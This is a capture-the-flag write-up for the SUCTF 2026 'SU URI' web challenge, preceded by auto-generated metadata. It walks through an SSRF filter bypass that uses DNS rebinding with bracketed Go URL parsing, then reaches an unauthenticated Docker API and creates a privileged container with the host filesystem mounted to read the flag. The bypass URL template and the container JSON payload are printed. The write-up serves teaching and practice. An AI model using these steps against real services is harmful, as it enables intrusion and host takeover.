---
title: "SU URI"
contest: "suctf-2026-writeups"
year: "2026"
difficulty: "medium"
vuln_type: "web_ssrf"
tags:
  - "Web"
  - "Difficulty"
  - "Hard"
  - "Flag"
  - "SUCTF"
  - "SsRF_tO_rC3_by_d0CkEr_15_s0_FUn"
attack_chain: "http://[make-1-2-3-4-rebind-TARGET-rr.1u.ms]:PORT/path → json → The `[domain]` notation is accepted by the vulnerable Go URL parser"
key_payload: "python3 solve.py / CTF{SsRF_tO_rC3_by_d0CkEr_15_s0_FUn}"
one_liner: "SU URI"
lesson: "- **DNS rebinding** bypasses SSRF protections that only check IP at resolution time
- **CVE-2025-47912** (Go net/url IPv4-in-brackets) enables reliable SSRF bypass
- **Docker API on port 2375** without authentication = game over (RCE via container creation)
- Always scan for internal services beyond the obvious targets - the Docker API was the real prize, not the SU Query service
- \"su_uri\" hints at URI parsing tricks, which were the key to bypassing SSRF protections"
quality: "medium"
full_path: "suctf-2026-writeups-SU URI.full.md"
meta_path: "suctf-2026-writeups-SU URI.meta.md"
images_removed: true
images_removed_count: 0
schema_version: "v3.1.0-GitHub-Import"
summary: "SU URI"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 3
images_count: 0
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/hax1ng/suctf-2026-writeups/blob/main/web/su_uri.md"
wp_author: "hax1ng"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（suctf-2026-writeups）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: suctf-2026-writeups"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# SU URI

# SU URI

**Category:** Web | **Difficulty:** Hard (800pt) | **Flag:** `SUCTF{SsRF_tO_rC3_by_d0CkEr_15_s0_FUn}`

## TL;DR
A webhook service with SSRF protections is exploited via DNS rebinding + CVE-2025-47912 (IPv4-in-brackets bypass) to discover an internal Docker API on port 2375. A privileged container is created to run `/readflag` on the host and capture the flag.

## What We're Given
Three identical webhook instances (ports 10011-10013) at `http://101.245.108.250`. Each hosts a "CloudHook Service" that accepts a URL and JSON body, then sends a POST request to the specified URL and returns the response. The webhook has SSRF protections blocking private IPs (127.0.0.1, 172.x, 10.x, etc.) and non-HTTP schemes.

## Initial Recon
- All three instances are identical Go HTTP servers (`Go-http-client/1.1`)
- The webhook sends POST requests to arbitrary URLs
- SSRF protection: resolves DNS, checks IP against blocklist, blocks private/internal ranges
- Only `http://` and `https://` schemes allowed

## The Vulnerability / Trick

### Step 1: SSRF Bypass via DNS Rebinding + IPv4-in-Brackets

The Go server runs a vulnerable version (pre-CVE-2025-47912 fix) that accepts IPv4 addresses in square brackets: `http://[192.168.0.1]/`. Combined with DNS rebinding via `1u.ms`:

```
http://[make-1-2-3-4-rebind-TARGET-rr.1u.ms]:PORT/path
```

This works because:
1. The `[domain]` notation is accepted by the vulnerable Go URL parser
2. DNS rebinding alternates between a safe IP (1.2.3.4) and the target IP
3. When the check gets the safe IP, the request passes; the actual connection then resolves to the target

### Step 2: Internal Network Discovery

Via SSRF, discovered the Docker network (`172.18.0.x`):
- `172.18.0.2-4:8080` - "SU Query" internal search service (3 replicas)
- `172.18.0.5:8080` - CloudHook webhook service
- `127.0.0.1:2375` - **Docker API** (the critical finding!)
- `127.0.0.1:8080` - CloudHook (same as external)

### Step 3: Docker API Exploitation

Port 2375 is the Docker daemon's REST API. Though most endpoints returned 404, container operations worked:
- `POST /v1.41/containers/create` - Create containers (201)
- `POST /v1.41/containers/{id}/start` - Start containers (204)
- `POST /v1.41/containers/{id}/attach` - Get container output (200)

### Step 4: RCE via Docker Container

Created a privileged container with host filesystem mounted and host PID namespace, then ran `/readflag`:

```json
{
    "Image": "alpine",
    "Cmd": ["sh", "-c", "chroot /host /readflag"],
    "HostConfig": {
        "Binds": ["/:/host:ro"],
        "PidMode": "host",
        "Privileged": true
    }
}
```

## Building the Exploit

The full exploit chain:

1. **SSRF to Docker API**: Use DNS rebinding in brackets to reach `127.0.0.1:2375`
2. **Create container**: POST to `/v1.41/containers/create` with host mount and privileged mode
3. **Start container**: POST to `/v1.41/containers/{id}/start`
4. **Read output**: POST to `/v1.41/containers/{id}/attach?stdout=true&stderr=true&logs=true`

All requests go through the webhook's SSRF with the bracket+DNS rebinding bypass.

## Bonus: SU Query Service

The internal SU Query service was a red herring / secondary challenge path:
- Required GET `/api/sign` (webhook only sends POST)
- Solved by creating Docker containers with `wget` to make GET requests
- Full crypto signing flow (WASM + JS) was implemented to query the service
- But the flag wasn't in the search results - it was on the host filesystem

## Running It
```
$ python3 solve.py
Creating privileged container...
Container: abc123
Starting container...
Output: SUCTF{SsRF_tO_rC3_by_d0CkEr_15_s0_FUn}
```

## Key Takeaways
- **DNS rebinding** bypasses SSRF protections that only check IP at resolution time
- **CVE-2025-47912** (Go net/url IPv4-in-brackets) enables reliable SSRF bypass
- **Docker API on port 2375** without authentication = game over (RCE via container creation)
- Always scan for internal services beyond the obvious targets - the Docker API was the real prize, not the SU Query service
- "su_uri" hints at URI parsing tricks, which were the key to bypassing SSRF protections
